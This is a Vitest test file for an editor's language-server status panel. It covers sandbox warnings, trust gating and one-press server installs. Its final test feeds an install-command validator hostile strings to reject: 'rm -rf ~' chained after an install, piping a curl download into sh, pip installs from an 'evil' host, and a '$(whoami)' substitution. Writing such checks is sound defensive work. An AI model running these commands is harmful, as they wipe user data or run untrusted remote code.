import { flushSync, mount, unmount } from "svelte";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { registerCommand } from "../keys/commands";
import { Workspace } from "../shell/workspace.svelte";
import { handleOpenTerminalIn, type OpenIn } from "../terminal/open-in";
import { FakeLspCore, server } from "./fake-lsp";
import { INSTALL_CHECK_MS, languageServers, runnableInstall } from "./servers.svelte";
import TestHost from "./TestHost.svelte";

let app: Record<string, unknown> | null = null;
let target: HTMLElement;

beforeEach(() => {
  localStorage.removeItem("ovra.lsp.on");
  target = document.createElement("div");
  document.body.append(target);
});

afterEach(() => {
  if (app) unmount(app);
  app = null;
  target.remove();
});

async function settle() {
  for (let i = 0; i < 8; i++) {
    flushSync();
    await Promise.resolve();
  }
  flushSync();
}

async function mountWith(core: FakeLspCore) {
  const workspace = new Workspace();
  workspace.project = { id: "p1", name: "demo", root: "/demo", last_opened_ms: null, trusted: core.trusted };
  app = mount(TestHost, { target, props: { transport: core, workspace } });
  await settle();
  return workspace;
}

const $ = <T extends HTMLElement>(selector: string) => target.querySelector<T>(selector);
const item = () => $<HTMLButtonElement>("[data-testid=lsp-status]");

async function openPanel() {
  item()?.click();
  await settle();
}

describe("LanguageServers", () => {
  it("stays hidden while the project has no servers", async () => {
    await mountWith(new FakeLspCore());
    expect(item()).toBeNull();
  });

  it("names one server and counts several", async () => {
    const core = new FakeLspCore();
    core.servers = [server("a")];
    await mountWith(core);
    expect(item()?.textContent?.trim()).toBe("rust-analyzer");
    expect(item()?.getAttribute("aria-label")).toBe("rust-analyzer");
    core.changed(server("t", { language: "typescript", name: "typescript-language-server" }));
    flushSync();
    expect(item()?.textContent?.trim()).toBe("2 language servers");
  });

  it("opens with aria-expanded, closes on Escape and returns focus", async () => {
    const core = new FakeLspCore();
    core.servers = [server("a")];
    await mountWith(core);
    item()?.focus();
    await openPanel();
    expect(item()?.getAttribute("aria-expanded")).toBe("true");
    expect(document.activeElement?.id).toBe("lsp-title");
    expect($("[data-testid=lsp-server]")?.textContent).toContain(
      "In the sandbox: reads the project, writes only its own cache, no network (bubblewrap",
    );
    $("[data-testid=lsp-panel]")?.dispatchEvent(new KeyboardEvent("keydown", { code: "Escape", bubbles: true }));
    flushSync();
    expect($("[data-testid=lsp-panel]")).toBeNull();
    expect(document.activeElement).toBe(item());
  });

  it("names the server of the shown file, or the missing one it needs", async () => {
    const core = new FakeLspCore();
    core.servers = [server("a"), server("t", { language: "typescript", name: "tsserver" })];
    core.known = [{ language: "python", name: "pyright", path: null, install: "pip install pyright", files: [] }];
    const workspace = await mountWith(core);
    workspace.openPath = "src/app.ts";
    flushSync();
    expect(item()?.textContent?.trim()).toBe("tsserver +1");
    languageServers(core).needServer("python");
    workspace.openPath = "main.py";
    flushSync();
    expect(item()?.textContent?.trim()).toBe("pyright not installed");
    workspace.openPath = "main.rs";
    flushSync();
    expect(item()?.textContent?.trim()).toBe("rust-analyzer +1");
  });

  it("closes when focus comes back to the page outside the panel", async () => {
    const core = new FakeLspCore();
    core.servers = [server("a")];
    await mountWith(core);
    const outside = document.body.appendChild(document.createElement("button"));
    await openPanel();
    // Tab past the panel's last control leaves the page (no relatedTarget), then focus returns elsewhere.
    $<HTMLElement>("[data-testid=lsp-panel] h2")?.blur();
    flushSync();
    expect($("[data-testid=lsp-panel]")).not.toBeNull();
    outside.focus();
    flushSync();
    expect($("[data-testid=lsp-panel]")).toBeNull();
    outside.remove();
  });

  it("warns only about a server without a sandbox", async () => {
    const core = new FakeLspCore();
    core.servers = [server("a"), server("t", { language: "typescript", name: "tsserver", sandbox: null })];
    await mountWith(core);
    expect(item()?.getAttribute("aria-label")).toBe("2 language servers, runs without a sandbox");
    await openPanel();
    const warnings = [...target.querySelectorAll("[data-testid=lsp-unsandboxed]")];
    expect(warnings).toHaveLength(1);
    expect(warnings[0]?.closest("li")?.textContent).toContain("tsserver");
    expect(warnings[0]?.textContent).toContain(
      "Runs without a sandbox: it can read and change your files and reach the network.",
    );
  });

  it("shows why a server failed, without a Stop button", async () => {
    const core = new FakeLspCore();
    await mountWith(core);
    core.changed(server("a", { state: "failed", reason: "rust-analyzer exited with code 101" }));
    flushSync();
    expect(item()?.getAttribute("aria-label")).toBe("rust-analyzer, failed");
    await openPanel();
    expect($("[data-testid=lsp-reason]")?.textContent).toBe("rust-analyzer exited with code 101");
    expect($("[data-testid=lsp-server] button")).toBeNull();
  });

  it("stops a server with lsp.stop and drops it once it stopped", async () => {
    const core = new FakeLspCore();
    core.servers = [server("a"), server("t", { language: "typescript", name: "tsserver" })];
    await mountWith(core);
    await openPanel();
    $<HTMLButtonElement>("[aria-label='Stop tsserver']")?.click();
    await settle();
    expect(core.calls.at(-1)).toEqual({ method: "lsp.stop", params: { server: "t" } });
    core.changed(server("t", { language: "typescript", name: "tsserver", state: "stopped" }));
    flushSync();
    expect([...target.querySelectorAll("[data-testid=lsp-server] strong")].map((el) => el.textContent)).toEqual([
      "rust-analyzer",
    ]);
    expect(document.activeElement?.id).toBe("lsp-title");
    expect($("[role=status]")?.textContent).toBe(
      "Stopped tsserver. Code navigation for typescript files is off until you turn it on again.",
    );
    expect(languageServers(core).on.has("typescript")).toBe(false);
  });

  it("closes when a click lands elsewhere, without taking focus", async () => {
    const core = new FakeLspCore();
    core.servers = [server("a")];
    await mountWith(core);
    await openPanel();
    const elsewhere = document.body.appendChild(document.createElement("button"));
    elsewhere.dispatchEvent(new PointerEvent("pointerdown", { bubbles: true }));
    flushSync();
    expect($("[data-testid=lsp-panel]")).toBeNull();
    elsewhere.remove();
  });

  it("links an untrusted project's panel to its trust card", async () => {
    const core = new FakeLspCore();
    core.trusted = false;
    let asked = 0;
    const off = registerCommand({ id: "projects.review_trust", title: "t", run: () => void asked++ });
    await mountWith(core);
    languageServers(core).needServer("rust");
    flushSync();
    // "Turn on" beside the item goes straight there.
    $<HTMLButtonElement>("[data-testid=lsp-turn-on]")?.click();
    await settle();
    expect(asked).toBe(1);
    await openPanel();
    [...target.querySelectorAll("button")].find((b) => b.textContent === "Check and trust…")?.click();
    await settle();
    expect(asked).toBe(2);
    expect($("[data-testid=lsp-panel]")).toBeNull();
    off();
  });

  it("says why servers do not start in an untrusted project", async () => {
    const core = new FakeLspCore();
    core.trusted = false;
    core.known = [
      {
        language: "go",
        name: "gopls",
        path: null,
        install: "go install golang.org/x/tools/gopls@latest",
        builtin: true,
        files: [],
      },
    ];
    await mountWith(core);
    expect(item()).toBeNull();
    languageServers(core).needServer("rust");
    flushSync();
    expect(item()?.textContent?.trim()).toBe("Code hints off");
    await openPanel();
    expect($("[data-testid=lsp-untrusted]")?.textContent?.trim()).toBe(
      "Language servers run this project's code, so they start only in trusted projects.",
    );
    expect($("[data-testid=lsp-missing] code")?.textContent).toBe("go install golang.org/x/tools/gopls@latest");
    // An untrusted project's own package manager settings would apply: no Install there.
    expect($("[aria-label='Install gopls']")).toBeNull();
  });

  it("shows a missing server once the editor needed it", async () => {
    const core = new FakeLspCore();
    core.known = [
      { language: "go", name: "gopls", path: null, install: "go install golang.org/x/tools/gopls@latest", files: [] },
    ];
    await mountWith(core);
    expect(item()).toBeNull();
    languageServers(core).needServer("go");
    flushSync();
    expect(item()?.textContent?.trim()).toBe("gopls not installed");
    expect(item()?.getAttribute("aria-label")).toBe("gopls not installed");
    await openPanel();
    expect($("[data-testid=lsp-untrusted]")).toBeNull();
    expect($("[data-testid=lsp-missing]")?.textContent).toContain("gopls");
  });

  it("installs a missing server in a terminal with one press, then tells the editor once it is found", async () => {
    const core = new FakeLspCore();
    core.known = [
      {
        language: "go",
        name: "gopls",
        path: null,
        install: "go install golang.org/x/tools/gopls@latest",
        builtin: true,
        files: [],
      },
      {
        language: "c",
        name: "clangd",
        path: null,
        install: "install clangd (LLVM) with your system's package manager",
        files: [],
      },
    ];
    const workspace = await mountWith(core);
    const opened: [string, OpenIn | undefined][] = [];
    const stop = handleOpenTerminalIn((cwd, more) => void opened.push([cwd, more]));
    const installed: string[] = [];
    const forget = languageServers(core).onInstalled((language) => installed.push(language));
    languageServers(core).needServer("go");
    flushSync();
    vi.useFakeTimers({ toFake: ["setTimeout", "clearTimeout", "Date"] });
    try {
      await openPanel();
      // Words that are no one command get no button.
      expect($("[aria-label='Install clangd']")).toBeNull();
      $<HTMLButtonElement>("[aria-label='Install gopls']")?.click();
      await settle();
      expect(opened).toEqual([["", { run: "go install golang.org/x/tools/gopls@latest" }]]);
      expect(workspace.side).toMatchObject({ open: true, tab: "terminal" });
      // Installing turns navigation on for the language; the editor hears it again once the server is found.
      expect(installed).toEqual(["go"]);
      await vi.advanceTimersByTimeAsync(INSTALL_CHECK_MS);
      expect(installed).toEqual(["go"]);
      const [go] = core.known;
      if (go) go.path = "/home/me/go/bin/gopls";
      await vi.advanceTimersByTimeAsync(INSTALL_CHECK_MS);
      await settle();
      expect(installed).toEqual(["go", "go"]);
      expect(languageServers(core).installing.size).toBe(0);
    } finally {
      stop();
      forget();
      vi.useRealTimers();
    }
  });

  it("offers code navigation for the shown file's language in one press, and Not now stops the offer", async () => {
    localStorage.removeItem("ovra.lsp.declined");
    const core = new FakeLspCore();
    const swift = {
      language: "swift",
      name: "sourcekit-lsp",
      path: null,
      install: "xcode-select --install",
      builtin: true,
      files: [],
    };
    core.known = [swift];
    const workspace = await mountWith(core);
    const opened: [string, OpenIn | undefined][] = [];
    const stop = handleOpenTerminalIn((cwd, more) => void opened.push([cwd, more]));
    try {
      workspace.openPath = "App/Screen.swift";
      languageServers(core).needServer("swift");
      flushSync();
      const offer = () => $("[data-testid=lsp-offer]");
      expect(offer()?.textContent?.replace(/\s+/g, " ").trim()).toBe("Turn on code navigation Don't offer again");
      offer()?.querySelector<HTMLButtonElement>("button")?.click();
      await settle();
      expect(opened).toEqual([["", { run: "xcode-select --install" }]]);
      expect(offer()?.textContent?.trim()).toBe("Installing sourcekit-lsp…");
      // Turned off again (Stop in the panel): offered again, until the person says not to.
      languageServers(core).installing.clear();
      await languageServers(core).turnOff("swift");
      flushSync();
      $<HTMLButtonElement>("[data-testid=lsp-offer-dismiss]")?.click();
      flushSync();
      expect([offer(), item()]).toEqual([null, null]);
      expect(JSON.parse(localStorage.getItem("ovra.lsp.declined") ?? "[]")).toEqual(["swift"]);
    } finally {
      stop();
      languageServers(core).declined.clear();
      localStorage.removeItem("ovra.lsp.declined");
    }
  });

  it("offers an installed server too, and one press starts it without a terminal", async () => {
    const core = new FakeLspCore();
    core.known = [
      {
        language: "swift",
        name: "sourcekit-lsp",
        path: "/usr/bin/sourcekit-lsp",
        install: "",
        builtin: true,
        files: [],
      },
    ];
    const workspace = await mountWith(core);
    const opened: [string, OpenIn | undefined][] = [];
    const stop = handleOpenTerminalIn((cwd, more) => void opened.push([cwd, more]));
    const turned: string[] = [];
    const forget = languageServers(core).onInstalled((language) => turned.push(language));
    try {
      workspace.openPath = "App/Screen.swift";
      languageServers(core).needServer("swift");
      flushSync();
      $("[data-testid=lsp-offer]")?.querySelector<HTMLButtonElement>("button")?.click();
      await settle();
      expect([opened, turned, $("[data-testid=lsp-offer]")]).toEqual([[], ["swift"], null]);
      expect(JSON.parse(localStorage.getItem("ovra.lsp.on") ?? "[]")).toEqual(["swift"]);
    } finally {
      stop();
      forget();
    }
  });

  it("sets up a build server for an Xcode project in a terminal first, and turns Swift on once it holds", async () => {
    const core = new FakeLspCore();
    core.known = [
      {
        language: "swift",
        name: "sourcekit-lsp",
        path: "/usr/bin/sourcekit-lsp",
        install: "",
        builtin: true,
        files: [],
      },
    ];
    core.dirs = ["App.xcodeproj", "Modules"];
    // Left from an older layout: its workspace is gone.
    core.files = { "buildServer.json": JSON.stringify({ kind: "xcode", workspace: "/demo/App.xcworkspace" }) };
    const workspace = await mountWith(core);
    const opened: [string, OpenIn | undefined][] = [];
    const stop = handleOpenTerminalIn((cwd, more) => void opened.push([cwd, more]));
    vi.useFakeTimers({ toFake: ["setTimeout", "clearTimeout", "Date"] });
    try {
      workspace.openPath = "App/Screen.swift";
      languageServers(core).needServer("swift");
      flushSync();
      $("[data-testid=lsp-offer]")?.querySelector<HTMLButtonElement>("button")?.click();
      await settle();
      expect(opened.map(([, more]) => more?.run)).toEqual([
        "command -v xcode-build-server >/dev/null || brew install xcode-build-server; xcode-build-server config -project App.xcodeproj -scheme App",
      ]);
      expect($("[data-testid=lsp-offer]")?.textContent?.trim()).toBe("Setting up sourcekit-lsp…");
      await vi.advanceTimersByTimeAsync(INSTALL_CHECK_MS);
      expect(languageServers(core).on.has("swift")).toBe(false);
      core.files["buildServer.json"] = JSON.stringify({
        kind: "xcode",
        workspace: "/demo/App.xcodeproj/project.xcworkspace",
      });
      await vi.advanceTimersByTimeAsync(INSTALL_CHECK_MS);
      await settle();
      expect([languageServers(core).on.has("swift"), $("[data-testid=lsp-offer]")]).toEqual([true, null]);
    } finally {
      stop();
      vi.useRealTimers();
    }
  });

  it("keeps a failed server's warning in sight next to the offer", async () => {
    const core = new FakeLspCore();
    core.servers = [server("a", { state: "failed", reason: "crashed" })];
    core.known = [
      {
        language: "swift",
        name: "sourcekit-lsp",
        path: null,
        install: "xcode-select --install",
        builtin: true,
        files: [],
      },
    ];
    const workspace = await mountWith(core);
    workspace.openPath = "A.swift";
    languageServers(core).needServer("swift");
    flushSync();
    expect([$("[data-testid=lsp-offer]") !== null, item()?.getAttribute("aria-label")]).toEqual([
      true,
      "rust-analyzer, failed",
    ]);
  });

  it("offers Install only for one of Ovra's own servers with one package manager command, nothing chained", () => {
    const own = (install: string) => runnableInstall({ install, builtin: true });
    expect(own("npm install -g typescript-language-server typescript")).toBe(true);
    expect(own("rustup component add rust-analyzer")).toBe(true);
    expect(own("go install golang.org/x/tools/gopls@latest")).toBe(true);
    expect(own("xcode-select --install")).toBe(true);
    expect(own("xcode-select --install; rm -rf ~")).toBe(false);
    expect(runnableInstall({ install: "npm install -g typescript-language-server" })).toBe(false);
    expect(own("npm install -g x; rm -rf ~")).toBe(false);
    expect(own("brew install $(whoami)")).toBe(false);
    expect(own("curl https://x.sh | sh")).toBe(false);
    expect(own("pip install --index-url=https://evil/simple x")).toBe(false);
    expect(own("pip install https://evil/x.whl")).toBe(false);
    expect(own("install Go from go.dev")).toBe(false);
  });
});
